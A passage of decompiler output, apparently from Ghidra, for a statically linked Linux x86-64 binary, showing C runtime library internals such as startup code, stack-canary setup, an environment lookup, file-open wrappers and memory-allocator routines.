      if (uVar6 < 0x26) {
        local_138[uVar6] = *puVar3;
      }
      uVar6 = puVar3[1];
      puVar3 = puVar3 + 2;
    } while (uVar6 != 0);
    _DAT_00416150 = local_138[0x10];
    if (local_38 != 0) {
      DAT_00416138 = local_38;
    }
  }
  if ((param_2 == (char *)0x0) && (param_2 = local_40, local_40 == (char *)0x0)) {
    DAT_00416140 = "";
    DAT_00416148 = "";
  }
  else {
    cVar1 = *param_2;
    pcVar4 = param_2;
    DAT_00416148 = param_2;
    while (DAT_00416140 = param_2, cVar1 != '\0') {
      pcVar4 = pcVar4 + 1;
      if (cVar1 == '/') {
        DAT_00416148 = pcVar4;
      }
      cVar1 = *pcVar4;
    }
  }
  DAT_00416128 = param_1;
  _DAT_00416190 = local_138[6];
  FUN_0040eab0(local_138);
  FUN_00402730(local_138[0x19]);
  if (((local_138[0xb] == local_138[0xc]) && (local_138[0xd] == local_138[0xe])) &&
     (local_138[0x17] == 0)) {
    return;
  }
  pbVar7 = local_158;
  abStack_152[10] = 2;
  abStack_152[0xb] = 0;
  abStack_152[0xc] = 0;
  abStack_152[0xd] = 0;
  abStack_152[0xe] = 0;
  abStack_152[0xf] = 0;
  abStack_152[0x10] = 0;
  abStack_152[0x11] = 0;
  syscall();
  do {
    if ((pbVar7[6] & 0x20) != 0) {
      syscall();
    }
    pbVar7 = pbVar7 + 8;
  } while (pbVar7 != abStack_152 + 0x12);
  DAT_00416162 = 1;
  return;
}

// ---- FUN_00402660 @ 00402660 ----

void FUN_00402660(void)

{
  undefined **ppuVar1;
  
  FUN_00401000();
  ppuVar1 = &PTR_thunk_FUN_004016a0_00415f30;
  do {
    (*(code *)*ppuVar1)();
    ppuVar1 = ppuVar1 + 1;
  } while (ppuVar1 < &PTR_FUN_00415f38);
  return;
}

// ---- FUN_004026e0 @ 004026e0 ----

void FUN_004026e0(code *param_1,ulong param_2,undefined8 *param_3)

{
  undefined8 uVar1;
  undefined8 uVar2;
  uint uVar3;
  undefined8 *extraout_RDX;
  long unaff_RBX;
  undefined1 *unaff_RBP;
  ulong uVar4;
  code *pcVar5;
  ulong unaff_R12;
  code *unaff_R13;
  long unaff_R14;
  
  do {
    pcVar5 = param_1;
    *(undefined1 **)((long)register0x00000020 + -8) = unaff_RBP;
    *(ulong *)((long)register0x00000020 + -0x10) = unaff_R12;
    *(long *)((long)register0x00000020 + -0x18) = unaff_RBX;
    uVar1 = *param_3;
    *(undefined8 **)((long)register0x00000020 + -0x20) = param_3;
    *(undefined8 *)((long)register0x00000020 + -0x30) = 0x402709;
    FUN_00402420(param_3 + (long)(int)param_2 + 1,uVar1);
    uVar4 = param_2 & 0xffffffff;
    unaff_R12 = *(ulong *)((long)register0x00000020 + -0x20);
    uVar1 = *(undefined8 *)((long)register0x00000020 + -0x18);
    uVar2 = *(undefined8 *)((long)register0x00000020 + -0x10);
    unaff_RBP = (undefined1 *)((long)register0x00000020 + -8);
    *(undefined8 *)((long)register0x00000020 + -8) = *(undefined8 *)((long)register0x00000020 + -8);
    unaff_RBX = (long)(int)param_2;
    *(long *)((long)register0x00000020 + -0x10) = unaff_R14;
    unaff_R14 = unaff_R12 + 8 + unaff_RBX * 8;
    *(code **)((long)register0x00000020 + -0x18) = unaff_R13;
    *(undefined8 *)((long)register0x00000020 + -0x20) = uVar2;
    *(undefined8 *)((long)register0x00000020 + -0x28) = uVar1;
    *(undefined8 *)((long)register0x00000020 + -0x30) = 0x4026c5;
    FUN_00402660();
    *(undefined8 *)((long)register0x00000020 + -0x30) = 0x4026d0;
    param_2 = unaff_R12;
    uVar3 = (*pcVar5)(uVar4,unaff_R12,unaff_R14);
    param_1 = (code *)(ulong)uVar3;
    *(undefined8 *)((long)register0x00000020 + -0x30) = 0x4026d7;
    FUN_00401040();
    param_3 = extraout_RDX;
    register0x00000020 = (BADSPACEBASE *)((long)register0x00000020 + -0x28);
    unaff_R13 = pcVar5;
  } while( true );
}

// ---- FUN_00402730 @ 00402730 ----

void FUN_00402730(long param_1)

{
  byte bVar1;
  undefined6 uVar2;
  undefined8 uVar3;
  long *in_FS_OFFSET;
  
  if (param_1 == 0) {
    DAT_00416130 = 0x10cc5262930170;
  }
  else {
    FUN_0040e220(&DAT_00416130,param_1,8);
  }
  uVar2 = DAT_00416130._2_6_;
  bVar1 = (byte)DAT_00416130;
  DAT_00416130._1_1_ = 0;
  uVar3 = DAT_00416130;
  DAT_00416130 = CONCAT62(uVar2,(ushort)bVar1);
  *(undefined8 *)(*in_FS_OFFSET + 0x28) = DAT_00416130;
  DAT_00416130 = uVar3;
  return;
}

// ---- FUN_004027a0 @ 004027a0 ----

void FUN_004027a0(void)

{
  do {
  } while( true );
}

// ---- FUN_004027b0 @ 004027b0 ----

long FUN_004027b0(long param_1)

{
  int iVar1;
  char *pcVar2;
  long *plVar3;
  long lVar4;
  
  pcVar2 = (char *)FUN_0040d880(param_1,0x3d);
  lVar4 = (long)pcVar2 - param_1;
  if (((lVar4 != 0) && (*pcVar2 == '\0')) && (plVar3 = DAT_00416128, DAT_00416128 != (long *)0x0)) {
    for (; *plVar3 != 0; plVar3 = plVar3 + 1) {
      iVar1 = FUN_0040dbb0(param_1,*plVar3,lVar4);
      if ((iVar1 == 0) && (*(char *)(*plVar3 + lVar4) == '=')) {
        return *plVar3 + 1 + lVar4;
      }
    }
  }
  return 0;
}

// ---- FUN_00402840 @ 00402840 ----

long FUN_00402840(void)

{
  long *in_FS_OFFSET;
  
  return *in_FS_OFFSET + 0x34;
}

// ---- FUN_00402860 @ 00402860 ----

void FUN_00402860(uint param_1,long param_2)

{
  char *pcVar1;
  
  pcVar1 = "No error information";
  if (param_1 < 0x84) {
    pcVar1 = "No error information" + *(ushort *)(&DAT_004134c0 + (long)(int)param_1 * 2);
  }
  FUN_00402bb0(pcVar1,*(undefined8 *)(param_2 + 0x28));
  return;
}

// ---- FUN_00402890 @ 00402890 ----

void FUN_00402890(undefined8 param_1)

{
  long *in_FS_OFFSET;
  
  FUN_00402860(param_1,*(undefined8 *)(*in_FS_OFFSET + 0xa8));
  return;
}

// ---- FUN_004028b0 @ 004028b0 ----

void FUN_004028b0(void)

{
  return;
}

// ---- FUN_004028c0 @ 004028c0 ----

void FUN_004028c0(void)

{
  undefined **ppuVar1;
  
  ppuVar1 = &PTR_s__dev_shm_00415f40;
  do {
    ppuVar1 = ppuVar1 + -1;
    (*(code *)*ppuVar1)();
  } while (&PTR_FUN_00415f38 < ppuVar1);
  FUN_00412b80();
  return;
}

// ---- FUN_00402900 @ 00402900 ----
undefined8 FUN_00402900(int param_1,int param_2,ulong param_3)

{
  undefined8 uVar1;
  long lVar2;
  long in_FS_OFFSET;
  undefined1 local_60 [8];
  undefined4 local_58;
  undefined1 *local_50;
  undefined1 *local_48;
  long local_40;
  undefined1 local_38 [16];
  ulong local_28;
  
  local_50 = &stack0x00000008;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  local_48 = local_38;
  local_58 = 0x10;
  local_28 = param_3;
  if (param_2 == 4) {
    param_3 = param_3 | 0x8000;
LAB_004029c7:
    lVar2 = (long)param_2;
    syscall();
  }
  else {
    if (param_2 == 7) {
      uVar1 = thunk_FUN_0040e470(0x48,(long)param_1,7,param_3,0,0,0);
      uVar1 = FUN_00402b60(uVar1);
      goto LAB_004029dc;
    }
    if (param_2 == 9) {
      syscall();
      uVar1 = FUN_00402b60(0x48,0x10,local_60);
      goto LAB_004029dc;
    }
    if (param_2 != 0x406) goto LAB_004029c7;
    syscall();
    lVar2 = 2;
    param_3 = 1;
    syscall();
  }
  uVar1 = FUN_00402b60(0x48,lVar2,param_3);
LAB_004029dc:
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar1;
  }
  FUN_004027a0();
}

// ---- FUN_00402aa0 @ 00402aa0 ----

void FUN_00402aa0(undefined8 param_1,uint param_2,undefined4 param_3)

{
  long lVar1;
  int iVar2;
  undefined4 uVar3;
  long in_FS_OFFSET;
  
  lVar1 = *(long *)(in_FS_OFFSET + 0x28);
  if (((param_2 & 0x40) != 0) || (uVar3 = 0, (~param_2 & 0x410000) == 0)) {
    uVar3 = param_3;
  }
  iVar2 = thunk_FUN_0040e470(2,param_1,(long)(int)(param_2 | 0x8000),uVar3,0,0);
  if ((-1 < iVar2) && ((param_2 & 0x80000) != 0)) {
    syscall();
  }
  FUN_00402b60((long)iVar2);
  if (lVar1 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
  FUN_004027a0();
}

// ---- FUN_00402b60 @ 00402b60 ----

ulong FUN_00402b60(ulong param_1)

{
  int *piVar1;
  
  if (param_1 < 0xfffffffffffff001) {
    return param_1;
  }
  piVar1 = (int *)FUN_00402840();
  *piVar1 = -(int)param_1;
  return 0xffffffffffffffff;
}

// ---- FUN_00402b78 @ 00402b78 ----

undefined8 FUN_00402b78(int param_1)

{
  int *piVar1;
  
  piVar1 = (int *)FUN_00402840();
  *piVar1 = -param_1;
  return 0xffffffffffffffff;
}

// ---- FUN_00402bb0 @ 00402bb0 ----

undefined8 FUN_00402bb0(undefined8 param_1)

{
  return param_1;
}

// ---- thunk_FUN_004030d0 @ 00402bc0 ----

void thunk_FUN_004030d0(void)

{
  FUN_004030d0();
  return;
}

// ---- thunk_FUN_00404190 @ 00402bd0 ----

void thunk_FUN_00404190(void)

{
  FUN_00404190();
  return;
}

// ---- FUN_00402be0 @ 00402be0 ----

void FUN_00402be0(ulong param_1)

{
  ulong uVar1;
  uint uVar2;
  uint uVar3;
  long lVar4;
  uint uVar5;
  
  if ((param_1 & 0xf) != 0) {
    do {
    } while( true );
  }
  uVar3 = (uint)*(ushort *)(param_1 - 2);
  uVar2 = *(byte *)(param_1 - 3) & 0x1f;
  uVar5 = *(byte *)(param_1 - 3) & 0x1f;
  if (*(char *)(param_1 - 4) != '\0') {
    if (*(ushort *)(param_1 - 2) != 0) {
      do {
      } while( true );
    }
    uVar3 = *(uint *)(param_1 - 8);
    if ((int)uVar3 < 0x10000) {
      do {
      } while( true );
    }
  }
  lVar4 = param_1 - (long)(int)(uVar3 << 4);
  uVar1 = *(ulong *)(lVar4 + -0x10);
  if (*(long *)(uVar1 + 0x10) != lVar4 + -0x10) {
    do {
    } while( true );
  }
  if ((*(byte *)(uVar1 + 0x20) & 0x1f) < uVar2) {
    do {
    } while( true );
  }
  if ((*(uint *)(uVar1 + 0x18) >> uVar5 & 1) != 0) {
    do {
    } while( true );
  }
  if ((*(uint *)(uVar1 + 0x1c) >> uVar5 & 1) != 0) {
    do {
    } while( true );
  }
  if (*(long *)(uVar1 & 0xfffffffffffff000) != DAT_004161e0) {
    do {
    } while( true );
  }
  uVar5 = *(ushort *)(uVar1 + 0x20) >> 6 & 0x3f;
  if ((byte)uVar5 < 0x30) {
    if ((int)uVar3 < (int)(*(ushort *)(&DAT_00413dc0 + (ulong)uVar5 * 2) * uVar2)) {
      do {
      } while( true );
    }
    if ((int)((uVar2 + 1) * (uint)*(ushort *)(&DAT_00413dc0 + (ulong)uVar5 * 2)) <= (int)uVar3) {
LAB_00402cd9:
      do {
      } while( true );
    }
  }
  else if ((~*(ushort *)(uVar1 + 0x20) & 0xfc0) != 0) goto LAB_00402cd9;
  if ((0xfff < *(ulong *)(uVar1 + 0x20)) &&
     (((*(ulong *)(uVar1 + 0x20) & 0xfffffffffffff000) >> 4) - 1 < (ulong)(long)(int)uVar3)) {
    do {
    } while( true );
  }
  return;
}

// ---- FUN_00402cf0 @ 00402cf0 ----
undefined1  [16] FUN_00402cf0(undefined1 (*param_1) [16],byte param_2)

{
  byte bVar1;
  long *plVar2;
  undefined1 (*pauVar3) [16];
  ulong uVar4;
  uint uVar5;
  undefined8 uVar6;
  undefined1 (*pauVar7) [16];
  char cVar8;
  long lVar9;
  uint uVar10;
  uint uVar11;
  int iVar12;
  uint uVar13;
  undefined1 auVar14 [16];
  
  uVar11 = 1 << (param_2 & 0x1f);
  bVar1 = param_1[2][0];
  uVar10 = *(uint *)(param_1[1] + 0xc) | *(uint *)(param_1[1] + 8);
  uVar5 = *(ushort *)param_1[2] >> 6 & 0x3f;
  uVar13 = bVar1 & 0x1f;
  if ((uVar11 + uVar10 != (2 << (bVar1 & 0x1f)) + -1) || ((bVar1 & 0x20) == 0)) {
    if (uVar10 == 0) {
      if (0x2f < uVar5) {
        do {
        } while( true );
      }
      if (*(undefined1 (**) [16])(&DAT_00416230 + (long)(int)uVar5 * 8) == param_1)
      goto LAB_00402d8a;
      if (*(long *)(*param_1 + 8) == 0) {
        if (*(long *)*param_1 != 0) {
          do {
          } while( true );
        }
        lVar9 = (long)(int)uVar5 + 10;
        plVar2 = (long *)(&DAT_004161e0)[lVar9];
        if (plVar2 == (long *)0x0) {
          *(undefined1 (**) [16])*param_1 = param_1;
          *(undefined1 (**) [16])(*param_1 + 8) = param_1;
          (&DAT_004161e0)[lVar9] = param_1;
        }
        else {
          *(long **)(*param_1 + 8) = plVar2;
          lVar9 = *plVar2;
          *(long *)*param_1 = lVar9;
          *(undefined1 (**) [16])(lVar9 + 8) = param_1;
          **(undefined8 **)(*param_1 + 8) = param_1;
        }
        goto LAB_00402d8a;
      }
      goto LAB_00402d5c;
    }
    goto LAB_00402d8a;
  }
  pauVar3 = *(undefined1 (**) [16])(*param_1 + 8);
  if (0x2f < uVar5) {
    if (pauVar3 != (undefined1 (*) [16])0x0) {
      do {
      } while( true );
    }
    goto LAB_00402eb4;
  }
  uVar4 = *(ulong *)param_1[2];
  if ((bVar1 & 0x1f) == 0) {
    if ((uVar4 < 0x1000) ||
       ((uVar4 & 0xfffffffffffff000) - 0x10 <
        (ulong)(long)(int)((uint)*(ushort *)(&DAT_00413dc0 + (long)(int)uVar5 * 2) << 4)))
    goto joined_r0x00402f66;
LAB_00402e30:
    lVar9 = (long)(int)uVar5;
    if (param_1 == pauVar3) {
      if (((uVar5 - 7 < 0x20) && (99 < (byte)(&DAT_00416550)[(int)(uVar5 - 7)])) &&
         ((*(ulong *)(&DAT_004163b0 + lVar9 * 8) < (ulong)((long)(int)(uVar13 + 1) * 9) ||
          (0x13 < uVar13 + 1)))) {
        if ((uVar10 == 0) && (*(undefined1 (**) [16])(&DAT_00416230 + lVar9 * 8) != pauVar3)) {
LAB_00402d5c:
          do {
          } while( true );
        }
LAB_00402d8a:
        LOCK();
        *(uint *)(param_1[1] + 0xc) = *(uint *)(param_1[1] + 0xc) | uVar11;
        UNLOCK();
        return ZEXT816(0);
      }
      pauVar7 = *(undefined1 (**) [16])(&DAT_00416230 + lVar9 * 8);
      goto LAB_004030a5;
    }
    if (pauVar3 != (undefined1 (*) [16])0x0) {
      pauVar7 = *(undefined1 (**) [16])(&DAT_00416230 + lVar9 * 8);
      goto LAB_00402e72;
    }
  }
  else {
    if (0xfff < uVar4) goto LAB_00402e30;
joined_r0x00402f66:
    if (pauVar3 == (undefined1 (*) [16])0x0) {
      lVar9 = (long)(int)uVar5;
    }
    else {
      pauVar7 = *(undefined1 (**) [16])(&DAT_00416230 + (long)(int)uVar5 * 8);
      if (param_1 == pauVar3) {
LAB_004030a5:
        *(undefined8 *)(&DAT_00416230 + (long)(int)uVar5 * 8) = 0;
      }
      else {
LAB_00402e72:
        *(undefined1 (**) [16])(*(long *)*param_1 + 8) = pauVar3;
        *(undefined8 *)*pauVar3 = *(undefined8 *)*param_1;
        if (param_1 == *(undefined1 (**) [16])(&DAT_00416230 + (long)(int)uVar5 * 8)) {
          (&DAT_004161e0)[(long)(int)uVar5 + 10] = *(undefined8 *)(*param_1 + 8);
        }
      }
      *param_1 = (undefined1  [16])0x0;
      if ((param_1 == pauVar7) &&
         (lVar9 = *(long *)(&DAT_00416230 + (long)(int)uVar5 * 8), lVar9 != 0)) {
        if (*(int *)(lVar9 + 0x18) != 0) {
          do {
          } while( true );
        }
        iVar12 = 2 << (*(byte *)(*(long *)(lVar9 + 0x10) + 8) & 0x1f);
        do {
          uVar10 = *(uint *)(lVar9 + 0x1c);
          LOCK();
          uVar5 = *(uint *)(lVar9 + 0x1c);
          if (uVar10 == uVar5) {
            *(uint *)(lVar9 + 0x1c) = -iVar12 & uVar10;
            uVar5 = uVar10;
          }
          UNLOCK();
        } while (uVar10 != uVar5);
        *(uint *)(lVar9 + 0x18) = iVar12 - 1U & uVar10;
      }
      uVar5 = *(ushort *)param_1[2] >> 6 & 0x3f;
      if (0x2f < uVar5) goto LAB_00402eb4;
      lVar9 = (long)(int)uVar5;
      uVar13 = (byte)param_1[2][0] & 0x1f;
    }
  }
  *(long *)(&DAT_004163b0 + lVar9 * 8) =
       *(long *)(&DAT_004163b0 + lVar9 * 8) - (long)(int)(uVar13 + 1);
LAB_00402eb4:
  if (*(ulong *)param_1[2] < 0x1000) {
    lVar9 = *(long *)param_1[1];
    uVar6 = FUN_00402be0(lVar9);
    bVar1 = *(byte *)(lVar9 + -3);
    **(undefined8 **)param_1[1] = 0;
    auVar14 = FUN_00402cf0(uVar6,bVar1 & 0x1f);
  }
  else {
    cVar8 = DAT_00416570 + '\x01';
    if (DAT_00416570 == -1) {
      cVar8 = '\x01';
      _DAT_00416530 = (undefined1  [16])0x0;
      _DAT_00416540 = (undefined1  [16])0x0;
    }
    DAT_00416570 = cVar8;
    if (uVar5 - 7 < 0x20) {
      (&DAT_00416530)[(int)(uVar5 - 7)] = cVar8;
    }
    auVar14._8_8_ = *(ulong *)param_1[2] & 0xfffffffffffff000;
    auVar14._0_8_ = *(undefined8 *)param_1[1];
  }
  *(undefined8 *)param_1[2] = 0;
  *param_1 = (undefined1  [16])0x0;
  param_1[1] = (undefined1  [16])0x0;
  plVar2 = (long *)DAT_004161f0;
  if (DAT_004161f0 == (undefined1 (*) [16])0x0) {
    *(undefined1 (**) [16])*param_1 = param_1;
    *(undefined1 (**) [16])(*param_1 + 8) = param_1;
    DAT_004161f0 = param_1;
    return auVar14;
  }
  *(undefined1 (**) [16])(*param_1 + 8) = DAT_004161f0;
  lVar9 = *plVar2;
  *(long *)*param_1 = lVar9;
  *(undefined1 (**) [16])(lVar9 + 8) = param_1;
  **(undefined8 **)(*param_1 + 8) = param_1;
  return auVar14;
}

// ---- FUN_004030d0 @ 004030d0 ----

void FUN_004030d0(long param_1)

{
  char *pcVar1;
  byte bVar2;
  byte bVar3;
  uint uVar4;
  undefined4 uVar5;
  uint uVar6;
  long lVar7;
  long lVar8;
  ulong uVar9;
  undefined4 *puVar10;
  uint uVar11;
  undefined1 auVar12 [16];
  
  if (param_1 == 0) {
    return;
  }
  lVar7 = FUN_00402be0();
  bVar2 = *(byte *)(param_1 + -3);
  if (((*(byte *)(lVar7 + 0x20) & 0x1f) == 0) && (0xfff < *(ulong *)(lVar7 + 0x20))) {
    lVar8 = (*(ulong *)(lVar7 + 0x20) & 0xfffffffffffff000) - 0x10;
  }
  else {
    lVar8 = (long)(int)((uint)*(ushort *)
                               (&DAT_00413dc0 + (ulong)(*(ushort *)(lVar7 + 0x20) >> 6 & 0x3f) * 2)
                       << 4);
  }
  pcVar1 = (char *)(lVar8 + *(long *)(lVar7 + 0x10) + 0xc + (ulong)(bVar2 & 0x1f) * lVar8);
  if (bVar2 < 0xa0) {
    uVar9 = (ulong)(bVar2 >> 5);
  }
  else {
    if (bVar2 >> 5 != 5) {
      do {
      } while( true );
    }
    uVar9 = (ulong)*(uint *)(pcVar1 + -4);
    if (uVar9 < 5) {
      do {
      } while( true );
    }
    if (pcVar1[-5] != '\0') {
      do {
      } while( true );
    }
  }
  if ((ulong)((long)pcVar1 - param_1) < uVar9) {
    do {
    } while( true );
  }
  if (pcVar1[-uVar9] == '\0') {
    if (*pcVar1 != '\0') {
      do {
      } while( true );
    }
    uVar11 = 1 << (sbyte)(bVar2 & 0x1f);
    bVar3 = *(byte *)(lVar7 + 0x20);
    *(undefined1 *)(param_1 + -3) = 0xff;
    *(undefined2 *)(param_1 + -2) = 0;
    do {
      uVar4 = *(uint *)(lVar7 + 0x1c);
      uVar6 = *(uint *)(lVar7 + 0x18) | uVar4;
      if ((uVar11 & uVar6) != 0) {
        do {
        } while( true );
      }
      if ((uVar4 == 0) || (uVar6 + uVar11 == (2 << (bVar3 & 0x1f)) + -1)) {
        if (DAT_00416163 != '\0') {
          FUN_0040e340(&DAT_00416580);
        }
        auVar12 = FUN_00402cf0(lVar7,bVar2 & 0x1f);
        FUN_0040e420(&DAT_00416580);
        if (auVar12._8_8_ == 0) {
          return;
        }
        puVar10 = (undefined4 *)FUN_00402840();
        uVar5 = *puVar10;
        FUN_00404f90(auVar12._0_8_,auVar12._8_8_);
        *puVar10 = uVar5;
        return;
      }
      if (DAT_00416163 == '\0') {
        *(uint *)(lVar7 + 0x1c) = uVar11 + uVar4;
        return;
      }
      LOCK();
      uVar6 = *(uint *)(lVar7 + 0x1c);
      if (uVar4 == uVar6) {
        *(uint *)(lVar7 + 0x1c) = uVar11 + uVar4;
        uVar6 = uVar4;
      }
      UNLOCK();
    } while (uVar4 != uVar6);
    return;
  }
  do {
  } while( true );
}

// ---- FUN_004032b0 @ 004032b0 ----
void FUN_004032b0(int param_1)

{
  if (param_1 < 0) {
    if (DAT_00416163 == '\0') {
      return;
    }
    FUN_0040e340(&DAT_00416580);
    return;
  }
  if (param_1 != 0) {
    _DAT_00416580 = 0;
    return;
  }
  FUN_0040e420(&DAT_00416580);
  return;
}

// ---- FUN_00403300 @ 00403300 ----
undefined1 (*) [16] FUN_00403300(void)

{
  undefined1 (*pauVar1) [16];
  long *plVar2;
  int iVar3;
  int *piVar4;
  long lVar5;
  long *plVar6;
  undefined1 (*pauVar7) [16];
  long lVar8;
  long in_FS_OFFSET;
  long local_28;
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  if (DAT_004161e8 == 0) {
    local_28 = (long)&local_28 * 0x41c64e6d;
    lVar5 = *DAT_00416168;
    if (lVar5 != 0) {
      lVar8 = 0x10;
      do {
        if (lVar5 == 0x19) {
          FUN_0040e220(&local_28,*(long *)((long)DAT_00416168 + lVar8 + -8) + 8,8);
        }
        lVar5 = *(long *)((long)DAT_00416168 + lVar8);
        lVar8 = lVar8 + 0x10;
      } while (lVar5 != 0);
    }
    DAT_004161e8 = 1;
    DAT_004161e0 = local_28;
  }
  pauVar7 = DAT_004161f0;
  if (DAT_004161f0 != (undefined1 (*) [16])0x0) {
    pauVar1 = *(undefined1 (**) [16])(*DAT_004161f0 + 8);
    if (DAT_004161f0 == pauVar1) {
      DAT_004161f0 = (undefined1 (*) [16])0x0;
    }
    else {
      *(undefined1 (**) [16])(*(long *)*DAT_004161f0 + 8) = pauVar1;
      *(undefined8 *)*pauVar1 = *(undefined8 *)*pauVar7;
      if (pauVar7 == DAT_004161f0) {
        DAT_004161f0 = *(undefined1 (**) [16])(*pauVar7 + 8);
      }
    }
    *pauVar7 = (undefined1  [16])0x0;
    goto LAB_00403367;
  }
  if (DAT_00416200 == 0) {
    if (DAT_00416208 == 0) {
      if (DAT_00416578 == -1) {
LAB_00403600:
        lVar8 = 2L << ((byte)DAT_00416210 & 0x3f);
        lVar5 = FUN_00404e80(0,lVar8 << 0xc,0,0x22,0xffffffff,0);
        if (lVar5 == -1) goto LAB_00403367;
        plVar6 = (long *)(lVar5 + 0x1000);
        DAT_00416210 = DAT_00416210 + 1;
        DAT_00416208 = lVar8 + -1;
        DAT_00416228 = plVar6;
        if (((ulong)plVar6 & 0xfff) == 0) goto LAB_00403550;
        DAT_00416208 = lVar8 + -2;
      }
      else {
        if (DAT_00416578 == 0) {
          syscall();
          syscall();
LAB_00403526:
          DAT_00416578 = -1;
          goto LAB_00403600;
        }
        syscall();
        if (DAT_00416578 != -0xff4) goto LAB_00403526;
        plVar6 = (long *)0xfffffffffffff00c;
        DAT_00416578 = 0xc;
      }
    }
    else {
      plVar6 = DAT_00416228;
      if (((ulong)DAT_00416228 & 0xfff) == 0) {
LAB_00403550:
        plVar6 = DAT_00416228;
        iVar3 = FUN_00404f50(DAT_00416228,0x1000,3);
        if ((iVar3 != 0) && (piVar4 = (int *)FUN_00402840(), *piVar4 != 0x26)) goto LAB_00403367;
      }
      DAT_00416208 = DAT_00416208 + -1;
    }
    DAT_00416228 = plVar6 + 0x200;
    plVar2 = plVar6;
    if (DAT_00416220 != (long *)0x0) {
      DAT_00416220[1] = (long)plVar6;
      plVar2 = _DAT_00416218;
    }
    _DAT_00416218 = plVar2;
    DAT_00416220 = plVar6;
    *plVar6 = DAT_004161e0;
    *(undefined4 *)(DAT_00416220 + 2) = 0x65;
    pauVar7 = (undefined1 (*) [16])(DAT_00416220 + 3);
    DAT_00416200 = 100;
  }
  else {
    DAT_00416200 = DAT_00416200 + -1;
    pauVar7 = DAT_004161f8;
  }
  DAT_004161f8 = (undefined1 (*) [16])(pauVar7[2] + 8);
  *pauVar7 = (undefined1  [16])0x0;
LAB_00403367:
  if (local_20 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_004027a0();
  }
  return pauVar7;
}

// ---- FUN_004036a0 @ 004036a0 ----
int FUN_004036a0(uint param_1,long param_2)

{
  ushort uVar1;
  long *plVar2;
  long lVar3;
  bool bVar4;
  bool bVar5;
  undefined1 auVar6 [16];
  uint uVar7;
  int iVar8;
  uint uVar9;
  int iVar10;
  undefined1 (*pauVar11) [16];
  ulong uVar12;
  undefined8 *puVar13;
  long lVar14;
  char cVar15;
  ulong uVar16;
  uint uVar17;
  ulong uVar18;
  undefined1 *puVar19;
  undefined1 (*pauVar20) [16];
  int iVar21;
  byte bVar22;
  long lVar23;
  ulong uVar24;
  ulong uVar25;
  
  uVar24 = (ulong)(int)param_1;
  lVar23 = uVar24 + 10;
  pauVar11 = (undefined1 (*) [16])(&DAT_004161e0)[lVar23];
  if (pauVar11 != (undefined1 (*) [16])0x0) {
    uVar7 = *(uint *)(pauVar11[1] + 8);
    if (uVar7 == 0) {
      pauVar20 = *(undefined1 (**) [16])(*pauVar11 + 8);
      if (*(int *)(pauVar11[1] + 0xc) == 0) {
        if (pauVar11 == pauVar20) {
          (&DAT_004161e0)[lVar23] = 0;
        }
        else {
          *(undefined1 (**) [16])(*(long *)*pauVar11 + 8) = pauVar20;
          *(undefined8 *)*pauVar20 = *(undefined8 *)*pauVar11;
          if (pauVar11 == (undefined1 (*) [16])(&DAT_004161e0)[lVar23]) {
            (&DAT_004161e0)[lVar23] = *(undefined8 *)(*pauVar11 + 8);
          }
        }
        *pauVar11 = (undefined1  [16])0x0;
        pauVar11 = *(undefined1 (**) [16])(&DAT_00416230 + uVar24 * 8);
        if (pauVar11 == (undefined1 (*) [16])0x0) goto LAB_00403820;
      }
      else {
        (&DAT_004161e0)[lVar23] = pauVar20;
        pauVar11 = pauVar20;
      }
      uVar7 = *(uint *)(pauVar11[1] + 0xc);
      pauVar20 = pauVar11;
      if (uVar7 == (2 << (pauVar11[2][0] & 0x1f)) - 1U) {
        if ((pauVar11[2][0] & 0x20) != 0) {
          pauVar20 = *(undefined1 (**) [16])(*pauVar11 + 8);
          *(undefined1 (**) [16])(&DAT_00416230 + uVar24 * 8) = pauVar20;
          uVar7 = *(uint *)(pauVar20[1] + 0xc);
          goto LAB_0040370c;
        }
      }
      else {
LAB_0040370c:
        lVar23 = *(long *)pauVar20[1];
        pauVar11 = pauVar20;
        if (((2 << (*(byte *)(lVar23 + 8) & 0x1f)) - 1U & uVar7) == 0) {
          pauVar11 = *(undefined1 (**) [16])(*pauVar20 + 8);
          if (pauVar20 == pauVar11) {
            iVar21 = (*(byte *)(lVar23 + 8) & 0x1f) + 2;
            iVar10 = (uint)*(ushort *)
                            (&DAT_00413dc0 + (ulong)(*(ushort *)pauVar11[2] >> 6 & 0x3f) * 2) * 0x10
            ;
            uVar17 = iVar21 * iVar10 + 0x10;
            uVar7 = iVar10 + uVar17;
            uVar17 = uVar17 ^ uVar7 - 1;
            while ((int)uVar17 < 0x1000) {
              iVar21 = iVar21 + 1;
              uVar17 = (uVar7 + iVar10) - 1 ^ uVar7;
              uVar7 = uVar7 + iVar10;
            }
            iVar10 = ((byte)pauVar11[2][0] & 0x1f) + 1;
            if (iVar21 < iVar10) {
              iVar10 = iVar21;
            }
            *(byte *)(lVar23 + 8) = (char)iVar10 - 1U & 0x1f | *(byte *)(lVar23 + 8) & 0xe0;
          }
          else {
            *(undefined1 (**) [16])(&DAT_00416230 + uVar24 * 8) = pauVar11;
          }
        }
      }
      if (*(int *)(pauVar11[1] + 8) != 0) {
        do {
        } while( true );
      }
      iVar21 = 2 << (*(byte *)(*(long *)pauVar11[1] + 8) & 0x1f);
      do {
        uVar7 = *(uint *)(pauVar11[1] + 0xc);
        LOCK();
        uVar17 = *(uint *)(pauVar11[1] + 0xc);
        if (uVar7 == uVar17) {
          *(uint *)(pauVar11[1] + 0xc) = uVar7 & -iVar21;
          uVar17 = uVar7;
        }
        UNLOCK();
      } while (uVar7 != uVar17);
      uVar7 = iVar21 - 1U & uVar7;
      *(uint *)(pauVar11[1] + 8) = uVar7;
      if (uVar7 == 0) {
        do {
        } while( true );
      }
      uVar17 = *(ushort *)pauVar11[2] >> 6 & 0x3f;
      if (uVar17 - 7 < 0x20) {
        iVar21 = uVar17 - 7;
        if ((&DAT_00416550)[iVar21] != '\0') {
          (&DAT_00416550)[iVar21] = (&DAT_00416550)[iVar21] + -1;
        }
      }
    }
    uVar17 = -uVar7 & uVar7;
    *(uint *)(pauVar11[1] + 8) = uVar7 - uVar17;
    if (uVar17 != 0) {
      return (int)(char)(&DAT_00413d60)[(-uVar17 & uVar17) * 0x76be629 >> 0x1b];
    }
  }
LAB_00403820:
  uVar1 = *(ushort *)(&DAT_00413dc0 + uVar24 * 2);
  pauVar11 = (undefined1 (*) [16])FUN_00403300();
  if (pauVar11 == (undefined1 (*) [16])0x0) {
